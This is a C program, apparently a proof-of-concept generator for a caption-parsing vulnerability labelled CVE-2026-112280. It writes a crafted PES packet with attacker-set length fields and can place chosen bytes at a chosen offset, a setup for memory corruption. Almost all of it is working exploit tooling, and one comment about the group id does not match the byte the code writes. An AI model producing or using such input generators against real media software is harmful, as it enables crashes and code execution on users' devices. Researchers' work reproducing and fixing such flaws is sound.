/* Local generator for CVE-2026-112280 crafted caption PES.
 * No network, no external input. All bytes are produced here.
 * Usage: genpes OUT L N PAT [PTR_OFF PTR_HEX]
 *   PTR_HEX is an even-length hex string written verbatim at data offset
 *   PTR_OFF; this models attacker-chosen bytes at a chosen offset.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char **argv)
{
    if (argc < 5) {
        fprintf(stderr, "usage: %s OUT L N PAT [PTR_OFF PTR_HEX]\n", argv[0]);
        return 2;
    }
    const char *out = argv[1];
    size_t L = (size_t)strtoul(argv[2], NULL, 0);
    size_t N = (size_t)strtoul(argv[3], NULL, 0);
    unsigned pat = (unsigned)strtoul(argv[4], NULL, 0);
    if (N > 255 || L > 0xffffff) return 2;

    size_t total = 3 + 5 + 1 + 3 + 5 + N; /* 17-byte prefix + N data bytes */
    unsigned char *buf = (unsigned char *)calloc(1, total);
    if (!buf) return 2;
    size_t k = 0;
    buf[k++] = 0x80;                       /* PES data group id */
    buf[k++] = 0xff;                       /* private stream id */
    buf[k++] = 0x00;                       /* reserved + PES header length */
    buf[k++] = 0x40;                       /* group id 0x10 = statement data */
    buf[k++] = 0; buf[k++] = 0; buf[k++] = 0; buf[k++] = 0;
    buf[k++] = 0x00;                       /* TMD = 00, no STM skip */
    buf[k++] = (unsigned char)((L >> 16) & 0xff);
    buf[k++] = (unsigned char)((L >> 8) & 0xff);
    buf[k++] = (unsigned char)(L & 0xff);
    buf[k++] = 0x1f;                       /* unit separator */
    buf[k++] = 0x20;                       /* statement body */
    buf[k++] = 0x00; buf[k++] = 0x00;
    buf[k++] = (unsigned char)(N & 0xff);  /* 24-bit unit size */
    for (size_t i = 0; i < N; i++)
        buf[k++] = (unsigned char)(pat + (i & 3));

    if (argc >= 7) {
        size_t off = (size_t)strtoul(argv[5], NULL, 0);
        const char *hex = argv[6];
        size_t hlen = strlen(hex);
        if (hlen % 2 || off + hlen / 2 > N) return 2;
        for (size_t i = 0; i < hlen / 2; i++) {
            unsigned b;
            if (sscanf(hex + 2 * i, "%2x", &b) != 1) return 2;
            buf[17 + off + i] = (unsigned char)b;
        }
        printf("GEN ptr_off=%zu ptr_bytes=%s\n", off, hex);
    }

    FILE *f = fopen(out, "wb");
    if (!f) { perror(out); return 2; }
    fwrite(buf, 1, total, f);
    fclose(f);
    printf("GEN out=%s L=%zu N=%zu PAT=0x%02x total=%zu\n",
           out, L, N, pat, total);
    return 0;
}
